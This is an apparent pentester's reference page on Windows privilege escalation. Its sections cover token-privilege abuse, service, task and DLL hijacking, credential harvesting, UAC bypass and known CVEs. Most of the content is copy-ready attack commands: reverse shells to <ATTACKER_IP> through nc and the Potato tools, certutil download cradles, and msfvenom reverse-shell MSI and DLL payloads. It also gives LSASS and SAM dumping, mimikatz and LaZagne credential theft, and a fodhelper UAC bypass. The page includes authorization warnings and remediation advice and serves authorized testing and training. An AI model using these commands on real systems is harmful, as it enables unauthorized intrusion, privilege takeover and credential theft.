

> 🏛️ [[🏛️ HOME]] · [[🗂️ WINPE_HUB]]

Windows Privilege Escalation — enumeration + exploitation reference.

> [!WARNING] Shell and interpretation rules
> 
> - Commands are **not** interchangeable between CMD, PowerShell, and a Linux attack box. Each block below is labelled; copy the right one.
> - Enumeration output is a **lead, not proof**. Confirm effective permissions, the execution identity, the trigger, and the actual path to higher privileges before calling something exploitable.
> - Perform credential-access and exploit testing **only on systems you are authorized to assess**. Keep notes and restore any changes you make.
> - Replace placeholders throughout: `<ATTACKER_IP>` (e.g. 172.16.5.25), `<LPORT>`, `<user>`, `<service>`, `<computername>`.

> [!TIP] The 30-second mindset You are looking for **one** of these: a process/service/task that runs as a higher identity and lets _you_ control what it executes or loads; a stored credential for a higher identity; a token privilege you can abuse; or a missing patch. Everything below is a way of finding one of those four.

---

## 0. Methodology At A Glance

> [!CHECK] Order of operations
> 
> 1. **Identity** — who am I, what token privileges, what groups, what integrity level.
> 2. **Host** — OS build, architecture, patch level, domain vs workgroup, installed software, running processes.
> 3. **Automated sweep** — run WinPEAS / PrivescCheck / Seatbelt to generate leads fast, then verify by hand.
> 4. **Services & tasks** — permissions, unquoted paths, writable binaries/dirs, registry ACLs.
> 5. **Credentials** — files, registry, Credential Manager, DPAPI, browsers, config/unattend/GPP.
> 6. **Config weaknesses** — AlwaysInstallElevated, LAPS readability, DLL/PATH hijack, UAC context.
> 7. **Kernel / CVE** — if nothing else, map missing patches to a public exploit.
> 8. **Validate → exploit → cleanup → document.**

> [!NOTE] Transfer & listener basics (reference)
> 
> ```bash
> # Attacker: serve a tool
> python3 -m http.server 8000
> # Attacker: catch a shell
> nc -lvnp 4444          # or: rlwrap nc -lvnp 4444
> ```
> 
> ```powershell
> # Target (PowerShell) — pull a tool
> iwr -Uri http://<ATTACKER_IP>:8000/winPEASx64.exe -OutFile C:\Windows\Temp\winpeas.exe
> certutil -urlcache -split -f http://<ATTACKER_IP>:8000/nc.exe C:\Windows\Temp\nc.exe   # CMD/PS
> ```

---

## 1. Quick Wins — Check These First

> [!EXAMPLE] Identity & basic context
> 
> ```powershell
> # Who am I and what can my token do?
> whoami
> whoami /all                # Everything: user SID, groups, privileges, integrity level
> whoami /groups             # Group memberships (look for Administrators, Backup Operators, etc.)
> whoami /priv               # Token privileges (Se* — the high-value ones)
> 
> # Users & groups
> net user                   # Local users
> net user <user>            # Detail on one user (group membership, last logon)
> net localgroup             # All local groups
> net localgroup administrators     # Who is local admin
> net accounts               # Password policy / lockout threshold (before you spray)
> 
> # Am I elevated right now? (PowerShell)
> [bool]([Security.Principal.WindowsIdentity]::GetCurrent().Groups -match 'S-1-5-32-544')
> whoami /groups | findstr /i "High Mandatory"   # High integrity = already elevated-ish
> ```

> [!EXAMPLE] Host facts
> 
> ```powershell
> systeminfo
> systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"
> hostname
> echo %USERDOMAIN% & echo %COMPUTERNAME%        # CMD — am I domain-joined?
> wmic qfe get HotFixID,InstalledOn              # Installed patches (CMD, if wmic present)
> Get-HotFix | Sort-Object InstalledOn           # PowerShell equivalent
> ```

> [!EXAMPLE] Environment, processes, network
> 
> ```powershell
> # Environment variables (creds sometimes live here)
> set                        # CMD
> Get-ChildItem Env:         # PowerShell
> 
> # What's running and as whom
> tasklist /v                # CMD — includes owning user
> Get-Process | Select-Object Name,Id,Path      # PowerShell
> 
> # Who else is logged on
> query user                 # or: qwinsta
> 
> # Network: listening services may be exploitable locally even if firewalled externally
> netstat -ano | findstr LISTENING
> ipconfig /all
> route print
> arp -a
> ```

> [!TIP] Note
> 
> - **High integrity but not "admin shell"?** You may just need a UAC bypass (§20), not a full privesc.
> - A locally-bound service on `127.0.0.1` (e.g. a DB on 3306, an admin web panel on 8080) is a very common path that external scanning never sees.

---

## 2. Token Privileges (High Value)

> [!EXAMPLE] Map the privilege to the technique
> 
> ```text
> whoami /priv   # Enabled matters more than present; some can be enabled on demand.
> ```
> 
> |Privilege|What it buys you|Typical abuse|
> |---|---|---|
> |`SeImpersonatePrivilege`|Impersonate a token handed to a service you control|Potato family (PrintSpoofer / God/Juicy/Rogue/Sweet/EfsPotato)|
> |`SeAssignPrimaryTokenPrivilege`|Assign a primary token to a new process|Some Potato variants; **not** a drop-in for SeImpersonate|
> |`SeBackupPrivilege`|Read **any** file, ACLs ignored|Dump SAM/SYSTEM, read protected files|
> |`SeRestorePrivilege`|Write **any** file, ACLs ignored|Overwrite a privileged binary / service DLL; registry restore|
> |`SeTakeOwnershipPrivilege`|Take ownership of any securable object|Own then re-ACL a binary/key you can replace|
> |`SeDebugPrivilege`|Open/inject into any process|Dump LSASS, migrate into a SYSTEM process|
> |`SeLoadDriverPrivilege`|Load a driver|Load a vulnerable driver (e.g. Capcom) → kernel|
> |`SeManageVolumePrivilege`|Volume maintenance|Can lead to arbitrary file write on some builds|

> [!EXAMPLE] SeImpersonate / SeAssignPrimaryToken — Potato family
> 
> ```powershell
> # Applicability depends on Windows build, token privileges, and service context — test, don't assume.
> # PrintSpoofer (needs SeImpersonate; works where print spooler/named-pipe path is reachable)
> PrintSpoofer.exe -i -c cmd
> PrintSpoofer.exe -c "C:\Windows\Temp\nc.exe <ATTACKER_IP> <LPORT> -e cmd"
> 
> # GodPotato (broad modern coverage; needs the right .NET runtime present)
> GodPotato.exe -cmd "cmd /c whoami"
> GodPotato.exe -cmd "C:\Windows\Temp\nc.exe <ATTACKER_IP> <LPORT> -e cmd.exe"
> 
> # JuicyPotato (legacy; needs a working CLSID for the target OS, x64, DCOM reachable)
> JuicyPotato.exe -l 1337 -p C:\Windows\System32\cmd.exe -a "/c C:\Windows\Temp\nc.exe <ATTACKER_IP> <LPORT> -e cmd.exe" -t *
> 
> # Others to try if the above fail: RoguePotato (-r <ATTACKER_IP> redirector), SweetPotato, EfsPotato, DeadPotato.
> ```
> 
> > [!WARNING] A privilege _appearing_ in `whoami /priv` does **not** prove a specific Potato works on that build. Confirm the CLSID (JuicyPotato), the runtime (GodPotato), and the service context before concluding.

> [!EXAMPLE] SeBackupPrivilege — read any file
> 
> ```powershell
> # Dump the registry hives even without admin (ACLs are bypassed for backup reads)
> reg save HKLM\SAM C:\Windows\Temp\SAM
> reg save HKLM\SYSTEM C:\Windows\Temp\SYSTEM
> reg save HKLM\SECURITY C:\Windows\Temp\SECURITY
> 
> # Or copy any protected file with a backup-aware tool (robocopy /b, diskshadow, or the
> # SeBackupPrivilege PowerShell module's Copy-FileSeBackupPrivilege).
> robocopy /b C:\Users\Administrator\Desktop C:\Windows\Temp flag.txt
> ```

> [!EXAMPLE] SeRestorePrivilege / SeTakeOwnership — write/own any object
> 
> ```powershell
> # SeTakeOwnership: take ownership, then grant yourself rights, then replace.
> takeown /f C:\Windows\System32\<target>.exe
> icacls C:\Windows\System32\<target>.exe /grant <user>:F
> # Common targets: utilman.exe / sethc.exe (logon-screen hijack), or a service binary.
> 
> # SeRestore: write over a binary a privileged service runs, then trigger it.
> ```
> 
> > [!NOTE] These are destructive. In a lab, back up the original file first and restore it in cleanup (§27).

> [!EXAMPLE] SeDebugPrivilege — dump LSASS / inject
> 
> ```powershell
> # Procdump (Sysinternals) — then parse offline with pypykatz/mimikatz
> procdump.exe -accepteula -ma lsass.exe C:\Windows\Temp\lsass.dmp
> # Offline (attacker): pypykatz lsa minidump lsass.dmp
> ```
> 
> > [!WARNING] LSASS protections (RunAsPPL / Credential Guard) and AV will often block this. Debug privilege alone is not a guarantee.

---

## 3. Service Misconfigurations

> [!EXAMPLE] Enumerate services
> 
> ```powershell
> # CMD: WMIC is deprecated and may be absent on newer Windows.
> wmic service get name,displayname,pathname,startmode | findstr /i "Auto"
> # PowerShell alternative
> Get-CimInstance Win32_Service | Where-Object StartMode -eq "Auto" |
>   Select-Object Name,StartName,StartMode,PathName
> # Inspect one service (CMD) — shows binary path and the account it runs as
> sc.exe qc <service>
> sc.exe queryex <service>        # PID + state
> ```

> [!EXAMPLE] (a) Weak service permissions — reconfigure binPath
> 
> ```powershell
> # Find services whose config YOU can change (SERVICE_CHANGE_CONFIG / WRITE_DAC / etc.)
> accesschk.exe -uwcqv "Authenticated Users" * /accepteula
> accesschk.exe -uwcqv "<user>" * /accepteula
> accesschk.exe -uwcqv %USERNAME% * /accepteula
> 
> # If you can change config, point binPath at your payload, then restart.
> sc.exe qc <service>                                  # record original binPath FIRST
> sc.exe config <service> binpath= "C:\Windows\Temp\rev.exe"   # note the space after binpath=
> sc.exe stop <service> & sc.exe start <service>
> # Lab-safe proof instead of a shell:
> sc.exe config <service> binpath= "cmd /c whoami > C:\Windows\Temp\svc-check.txt"
> ```
> 
> > [!WARNING] `binpath=` requires a space after the `=`. Reconfiguring a real service is disruptive — restore the original binPath in cleanup.

> [!EXAMPLE] (b) Writable service binary or directory
> 
> ```powershell
> # Can you overwrite the EXE the service runs, or drop a same-named EXE in its folder?
> icacls "C:\Program Files\<Service>\<service.exe>"      # look for (F) full or (W)/(M) write for you
> icacls "C:\Program Files\<Service>\"                   # writable dir = replace or plant
> # Replace binary (back up original), restart service → runs as the service account.
> ```

> [!EXAMPLE] (c) Unquoted service paths
> 
> ```powershell
> # A path with spaces and no quotes lets Windows try each segment as an EXE.
> # e.g. C:\Program Files\Some App\service.exe  → tries C:\Program.exe, then C:\Program Files\Some.exe ...
> wmic service get name,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """
> # PowerView / PowerUp finds + weaponizes these automatically:
> Get-UnquotedService ; Write-ServiceBinary   # (PowerUp; function names vary by version)
> # Exploit: drop a writable EXE named after the first unquoted segment in a writable dir on the path.
> ```
> 
> > [!WARNING] An unquoted path is only exploitable if you can **write** to one of the intermediate directories AND the service runs as a higher identity. A space alone is not a finding.

> [!EXAMPLE] (d) Weak registry permissions on a service
> 
> ```powershell
> # Even if sc config is denied, you may be able to edit the service's registry key directly.
> accesschk.exe -kvuqsw "Authenticated Users" HKLM\System\CurrentControlSet\Services /accepteula
> # If writable: set ImagePath to your payload.
> reg add HKLM\System\CurrentControlSet\Services\<service> /v ImagePath /t REG_EXPAND_SZ /d "C:\Windows\Temp\rev.exe" /f
> ```

---

## 4. Scheduled Tasks

> [!EXAMPLE] Enumerate tasks
> 
> ```powershell
> schtasks /query /fo LIST /v                          # Verbose list (CMD/PS)
> # Enabled tasks + the identity they run as (PowerShell)
> Get-ScheduledTask | Where-Object { $_.State -ne "Disabled" } |
>   Select-Object TaskPath,TaskName,State,@{N="RunAs";E={$_.Principal.UserId}}
> 
> # Focus: tasks running as SYSTEM/admin with a writable script/binary.
> schtasks /query /fo LIST /v | findstr /i /c:"TaskName:" /c:"Run As User:" /c:"Task To Run:"
> ```
> 
> > [!NOTE] `findstr` has no `\|` OR in this form — pass multiple `/c:"..."` instead.

> [!EXAMPLE] Exploit
> 
> ```powershell
> # Check write access to the task's target (script/exe), then overwrite it.
> icacls "C:\Scripts\cleanup.ps1"
> # If writable and the task runs as SYSTEM: append your payload and wait for/force the trigger.
> # Force a run (if you can) to avoid waiting:
> schtasks /run /tn "<TaskName>"
> ```

---

## 5. Startup, Autoruns & Writable Binaries

> [!EXAMPLE] Autorun locations
> 
> ```powershell
> # Run/RunOnce keys (per-machine = runs for whoever logs on, incl. admins)
> reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
> reg query HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce
> reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run
> 
> # Startup folders — if writable, drop a payload that runs when an admin logs in.
> dir "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp"
> dir "C:\Users\<admin>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup"
> 
> # Sysinternals Autoruns (GUI/CLI) is the most thorough:
> autorunsc.exe -accepteula -a * -c       # CSV of everything that auto-starts
> ```
> 
> > [!TIP] Check `icacls` on each autorun **binary** and on the **key** itself (`accesschk -kvuqsw`). Either being writable can be a path.

---

## 6. AlwaysInstallElevated (MSI Privesc)

> [!EXAMPLE] AlwaysInstallElevated
> 
> ```powershell
> # BOTH keys must be 1.
> reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
> reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
> # PowerShell:
> Get-ItemProperty HKLM:\Software\Policies\Microsoft\Windows\Installer -Name AlwaysInstallElevated -EA SilentlyContinue
> Get-ItemProperty HKCU:\Software\Policies\Microsoft\Windows\Installer -Name AlwaysInstallElevated -EA SilentlyContinue
> 
> # If both = 1, build a malicious MSI
> msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=<LPORT> -f msi -o privesc.msi
> msfvenom -p windows/adduser USER=hacker PASS=Hacker123! -f msi -o adduser.msi
> 
> # Run on target (installs as SYSTEM)
> msiexec /quiet /qn /i C:\Windows\Temp\privesc.msi
> 
> # Metasploit module
> use exploit/windows/local/always_install_elevated
> ```

---

## 7. DLL Hijacking & PATH Interception

> [!EXAMPLE] DLL hijacking
> 
> ```powershell
> # Step 1: find a privileged process that looks for a DLL it can't find.
> #   Procmon filter: Result = NAME NOT FOUND, Path ends with .dll (run on a lab box with same config).
> # Step 2: understand the search order (depends on load method, KnownDLLs, Safe DLL Search Mode,
> #   SetDllDirectory, manifests/redirection) — don't treat one list as universal.
> # Step 3: find a writable directory that the privileged process searches.
> echo %PATH%                                   # CMD
> icacls "C:\Some\Writable\PathDir"
> # Step 4: build the DLL and name it exactly what's missing.
> msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=<LPORT> -f dll -o <missing>.dll
> # Step 5: place it, then restart the service / trigger the process.
> sc stop <service> & sc start <service>
> ```

> [!EXAMPLE] PATH interception (missing-binary variant)
> 
> ```powershell
> # If a privileged task/service calls a bare command name (e.g. "backup.exe" with no full path),
> # and a writable directory appears EARLIER in %PATH%, drop your EXE there.
> # Audit every PATH dir's ACLs individually:
> for %A in ("%PATH:;=" "%") do @icacls %A    # CMD-ish; or loop in PowerShell
> ```
> 
> > [!WARNING] Confirm a real load attempt, a writable search location, a privileged identity, **and** a trigger. PowerUp/PowerSploit DLL function names vary by version — verify with `Get-Command *DLL*` rather than assuming.

---

## 8. Registry & Stored Credentials

> [!EXAMPLE] Registry password hunt
> 
> ```powershell
> reg query HKLM /f password /t REG_SZ /s
> reg query HKCU /f password /t REG_SZ /s
> 
> # AutoLogon (often plaintext DefaultPassword!)
> reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
> 
> # VNC
> reg query "HKCU\Software\ORL\WinVNC3\Password"
> reg query "HKCU\Software\TightVNC\Server"
> 
> # PuTTY sessions (proxy creds sometimes; session passwords usually not cleartext)
> reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s
> 
> # SNMP / other app keys
> reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
> ```

> [!EXAMPLE] History & file search
> 
> ```powershell
> # PowerShell history (gold mine)
> type C:\Users\<user>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
> Get-Content (Get-PSReadLineOption).HistorySavePath
> 
> # Search files for secrets
> findstr /s /i /m /c:"password" *.txt *.ini *.cfg *.config *.xml *.bat *.ps1 *.yml *.json
> dir /s /b *pass* *cred* *vnc* *.kdbx *.config 2>nul        # CMD
> Get-ChildItem C:\ -Recurse -Include *.config,*.ini,*.xml -EA SilentlyContinue |
>   Select-String -Pattern "password|pwd|secret|connectionString"      # PowerShell
> ```

> [!EXAMPLE] Unattend / GPP / RDP / WiFi — classic credential files
> 
> ```powershell
> # Unattended install leftovers (Base64 or plaintext admin password)
> type C:\Windows\Panther\Unattend.xml
> type C:\Windows\Panther\Autounattend.xml
> type C:\Windows\System32\Sysprep\sysprep.xml
> dir /s /b C:\unattend.xml C:\sysprep.inf 2>nul
> 
> # Group Policy Preferences cPassword (AES key is public → trivially decrypted)
> findstr /S /I cpassword \\<DOMAIN>\sysvol\<DOMAIN>\policies\*.xml
> #   Decrypt (attacker): gpp-decrypt <cpassword>
> 
> # Saved RDP credentials / .rdp files
> dir /s /b *.rdp 2>nul
> cmdkey /list                 # shows targets with saved RDP/Windows creds
> 
> # Saved WiFi keys (local admin)
> netsh wlan show profiles
> netsh wlan show profile name="<SSID>" key=clear
> 
> # Web app configs
> type C:\inetpub\wwwroot\web.config
> ```

---

## 9. Credential Manager, runas & Browsers

> [!EXAMPLE] Windows Credential Manager + runas /savecred
> 
> ```powershell
> cmdkey /list                               # stored creds (Windows/RDP/generic)
> vaultcmd /list
> vaultcmd /listcreds:"Windows Credentials" /all
> 
> # If a cred is saved for a higher-priv account, reuse it WITHOUT knowing the password:
> runas /savecred /user:<DOMAIN>\<admin> "C:\Windows\Temp\rev.exe"
> 
> # Mimikatz vault/cred (needs rights)
> mimikatz# vault::cred
> mimikatz# vault::list
> ```

> [!EXAMPLE] Bulk credential tooling
> 
> ```powershell
> # LaZagne — browsers, mail, DBs, Wi-Fi, etc.
> LaZagne.exe all
> LaZagne.exe browsers
> LaZagne.exe windows
> 
> # SharpChrome / browser cookies+logins (syntax varies by release; profile encryption may block)
> SharpChrome.exe logins
> ```
> 
> > [!NOTE] Modern Chrome/Edge bind cookies to DPAPI + app-bound encryption; dumping may need the user's context or newer tooling.

---

## 10. DPAPI — Credential Extraction

> [!EXAMPLE] DPAPI
> 
> ```powershell
> # DPAPI protects user-/machine-scoped blobs. Decryption needs the right context, the master key
> # (or domain backup key), and matching credential type. A password or SYSTEM alone ≠ guaranteed decrypt.
> 
> # Find credential blobs
> dir C:\Users\<user>\AppData\Local\Microsoft\Credentials\ /a
> dir C:\Users\<user>\AppData\Roaming\Microsoft\Credentials\ /a
> # Find master keys
> dir C:\Users\<user>\AppData\Roaming\Microsoft\Protect\ /a /s
> 
> # Mimikatz (user session or SYSTEM)
> mimikatz# sekurlsa::dpapi
> mimikatz# dpapi::cred /in:C:\Users\<user>\AppData\Local\Microsoft\Credentials\<file>
> mimikatz# dpapi::masterkey /in:C:\Users\<user>\...\Protect\<SID>\<file> /password:<userpass>
> 
> # SharpDPAPI (.NET)
> SharpDPAPI.exe credentials
> SharpDPAPI.exe triage
> SharpDPAPI.exe machinemasterkeys        # needs admin
> ```

---

## 11. SAM / SYSTEM Dump & HiveNightmare

> [!EXAMPLE] Dump local hashes (admin/SYSTEM)
> 
> ```powershell
> # Method 1: Volume Shadow Copy (bypasses file locks)
> vssadmin create shadow /for=C:
> vssadmin list shadows                       # note the actual HarddiskVolumeShadowCopy<N>
> copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy<N>\Windows\System32\config\SAM C:\Windows\Temp\SAM
> copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy<N>\Windows\System32\config\SYSTEM C:\Windows\Temp\SYSTEM
> 
> # Method 2: reg save
> reg save HKLM\SAM C:\Windows\Temp\SAM
> reg save HKLM\SYSTEM C:\Windows\Temp\SYSTEM
> 
> # Crack/parse offline (attacker)
> secretsdump.py -sam SAM -system SYSTEM LOCAL
> 
> # Method 3: Mimikatz (rights + no LSASS protection)
> mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"
> mimikatz.exe "token::elevate" "lsadump::sam" "exit"
> ```

> [!EXAMPLE] HiveNightmare / SeriousSAM — CVE-2021-36934 (no admin needed!)
> 
> ```powershell
> # On vulnerable builds, the SAM/SYSTEM/SECURITY hives are world-readable via shadow copies.
> # Check if a low-priv user can read SAM:
> icacls C:\Windows\System32\config\SAM        # "BUILTIN\Users:(I)(RX)" = vulnerable
> # Exploit: read the hives out of a VSS snapshot (tools: HiveNightmare / PowerShell PoCs),
> # then parse with secretsdump as above.
> ```
> 
> > [!WARNING] This is a true low-priv-to-hashes bug on affected builds — always check the SAM ACL early.

---

## 12. LAPS (Local Administrator Password Solution)

> [!EXAMPLE] LAPS
> 
> ```powershell
> # Legacy LAPS: ms-Mcs-AdmPwd. Windows LAPS: msLAPS-Password / encrypted attrs. Read is ACL-gated.
> dir "C:\Program Files\LAPS\CSE\"
> Get-Command Get-AdmPwdPassword -EA SilentlyContinue
> 
> # Read the password (needs domain context + rights)
> Get-ADComputer -Identity <computername> -Properties ms-Mcs-AdmPwd |
>   Select-Object Name,ms-Mcs-AdmPwd
> 
> # From Linux (netexec)
> netexec ldap 172.16.5.5 -u <user> -p <pass> -M laps
> netexec smb  172.16.5.25 -u <user> -p <pass> -M laps
> 
> # Who is allowed to read it (PowerView)
> Find-AdmPwdExtendedRights -Identity <OU>
> ```

---

## 13. UAC Bypass

> [!EXAMPLE] UAC
> 
> ```powershell
> # Current UAC consent level
> reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
> #  0 elevate w/o prompt · 1 creds(secure desktop) · 2 consent(secure desktop)
> #  3 creds · 4 consent · 5 consent for non-Windows binaries (common default)
> 
> # Method 1: fodhelper (legacy; build/integrity/policy dependent)
> New-Item "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force
> New-ItemProperty "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name DelegateExecute -Value "" -Force
> Set-ItemProperty  "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "cmd /c start C:\Windows\Temp\shell.exe"
> Start-Process "C:\Windows\System32\fodhelper.exe"
> 
> # Method 3: Metasploit / suggester
> use exploit/windows/local/bypassuac_fodhelper
> use post/multi/recon/local_exploit_suggester
> 
> # UACME (collection) — https://github.com/hfiref0x/UACME
> Akagi64.exe 23      # fodhelper
> Akagi64.exe 41      # schtasks
> ```
> 
> > [!NOTE] UAC bypass turns a medium-integrity admin into a high-integrity admin. It is **not** privesc for a non-admin user.

---

## 14. Kernel Exploits & Missing Patches

> [!EXAMPLE] Find the gap, map it to an exploit
> 
> ```powershell
> # Collect patch state
> systeminfo > sysinfo.txt
> wmic qfe get HotFixID,InstalledOn
> Get-HotFix
> 
> # Attacker-side suggesters
> # Windows Exploit Suggester - Next Generation
> wesng.py --update ; wesng.py sysinfo.txt
> # Watson / Sherlock (on target, .NET/PowerShell) — enumerate missing KBs → known local exploits
> Watson.exe
> ```
> 
> > [!WARNING] Kernel exploits can **bluescreen** the target. Reserve for labs or last resort, and only after confirming the exact build (`winver` / `[Environment]::OSVersion`).

---

## 15. Known-CVE Quick Reference

> [!INFO] Check these by build — each has a public PoC
> 
> |CVE|Name|Condition / win|
> |---|---|---|
> |CVE-2021-36934|HiveNightmare / SeriousSAM|SAM world-readable → local hashes, no admin|
> |CVE-2021-1675 / CVE-2021-34527|PrintNightmare|Spooler running → SYSTEM via driver install|
> |CVE-2021-34484 / CVE-2022-21919|User Profile Service|Local privesc on patched-then-regressed builds|
> |CVE-2020-1472|Zerologon|**Domain** DC takeover (not local, but note if DC)|
> |CVE-2019-1388|UAC certificate dialog|GUI → SYSTEM via hhupd.exe cert "View"|
> |CVE-2016-0099 / MS16-032|Secondary Logon|Classic token-handle race|
> 
> > [!NOTE] Spooler check for PrintNightmare: `Get-Service Spooler`. Only chase a CVE after matching the exact OS build and patch level.

---

## 16. Special Groups (non-admin → admin)

> [!INFO] Membership worth checking in `whoami /groups`
> 
> - **Backup Operators** → `SeBackup`/`SeRestore` → dump SAM/SYSTEM (see §2, §11).
> - **Server Operators** → start/reconfigure services → SYSTEM.
> - **Event Log Readers** → read logs that may contain command-line creds.
> - **DnsAdmins** (domain) → load a malicious DLL into the DNS service → SYSTEM on DC.
> - **Hyper-V Administrators**, **Print Operators**, **Account Operators** — each has a known abuse path.
> 
> ```powershell
> whoami /groups | findstr /i "Operators Backup DnsAdmins Hyper-V"
> ```

---

## 17. Automated Windows Enumeration

> [!EXAMPLE] Run one, verify by hand
> 
> ```powershell
> # WinPEAS — most comprehensive
> .\winPEASx64.exe
> .\winPEASx64.exe quiet > winpeas_out.txt
> .\winPEASx64.exe -h                 # check this build's valid categories before assuming one
> 
> # PrivescCheck (pure PowerShell, no binary)
> . .\PrivescCheck.ps1; Invoke-PrivescCheck -Extended -Report PrivescCheck_Report
> 
> # PowerUp (PowerSploit — older but reliable)
> . .\PowerUp.ps1; Invoke-AllChecks
> 
> # Seatbelt (.NET situational awareness)
> .\Seatbelt.exe -group=all > seatbelt_out.txt
> .\Seatbelt.exe -group=user
> .\Seatbelt.exe CredEnum
> 
> # accesschk (Sysinternals) — the workhorse for ACL checks referenced throughout
> accesschk.exe -accepteula -uwcqv "%USERNAME%" *
> ```
> 
> > [!TIP] Automated output is **leads**. Pick the two or three most promising and prove them manually — don't paste every "potential" finding into a report.

---

## 18. Defensive Context — Know What's Blocking You

> [!EXAMPLE] AV / AppLocker / Constrained Language Mode
> 
> ```powershell
> # Defender status
> Get-MpComputerStatus | Select RealTimeProtectionEnabled,AntivirusEnabled
> # AppLocker policy (what can you even execute?)
> Get-AppLockerPolicy -Effective -Xml
> # PowerShell language mode — FullLanguage vs ConstrainedLanguage changes what scripts run
> $ExecutionContext.SessionState.LanguageMode
> # LSA protection (affects LSASS dumping)
> reg query HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL
> ```
> 
> > [!NOTE] Knowing CLM is on, or that AppLocker blocks `C:\Windows\Temp`, saves you from "why did my shell die" — write to an allowed path (e.g. `C:\Windows\System32\spool\drivers\color`) and prefer living-off-the-land binaries.

---

## 19. PrivEsc Decision Checklist

> [!CHECK] Follow this order
> 
> 1. **Identity:** `whoami /all` — user, groups, integrity level, enabled privileges.
> 2. **Host:** `systeminfo`, OS build, architecture, patch level, domain/workgroup, security controls.
> 3. **Automated sweep:** WinPEAS/PrivescCheck/Seatbelt → shortlist.
> 4. **Services:** auto-start, run-as account, binary/dir ACLs, unquoted paths, registry ACLs, SERVICE_CHANGE_CONFIG.
> 5. **Tasks:** privileged identities, writable script/binary paths, triggers.
> 6. **Credentials:** config/unattend/GPP, history, Credential Manager + runas /savecred, DPAPI, browsers, SAM ACL.
> 7. **Config weaknesses:** AlwaysInstallElevated, LAPS readability, DLL/PATH hijack, UAC context, special groups.
> 8. **Kernel/CVE:** map missing patches only if nothing above lands.
> 9. **Validate:** prove prerequisites + impact in a controlled way. A suspicious setting is not a working path.
> 10. **Cleanup & document** (§20).

> [!WARNING] Common false positives
> 
> - A path with spaces is **not** an exploitable unquoted path without a writable segment **and** privileged execution.
> - A writable service binary/dir is useless if no privileged service runs it.
> - A listed token privilege does not prove a specific Potato works on that build.
> - A credential file may not decrypt without the right user/machine context or DPAPI master key.
> - A LAPS attribute existing in schema ≠ the target uses it, ≠ you can read it.
> - UAC bypass only helps an account that is _already_ a local admin.

---

## 20. Cleanup & OPSEC (lab discipline)

> [!NOTE] Before you leave
> 
> - Restore any `sc config` binPath, registry ImagePath, task target, or replaced binary to its original value.
> - Delete payloads, dumps (`SAM`/`SYSTEM`/`lsass.dmp`), and shadow copies you created (`vssadmin delete shadows`).
> - Record: the exact misconfig, the proof command, the identity gained, timestamps, and the remediation.
> - Remediation one-liners to hand the client: quote service paths, tighten binary/dir ACLs, patch to current build, enable LAPS, set `RunAsPPL`, remove AlwaysInstallElevated GPOs, clear GPP cPassword.

---

> [!INFO] 🗂️ Navigation Section hub → [[🗂️ WINPE_HUB]] · Manual home → [[README]]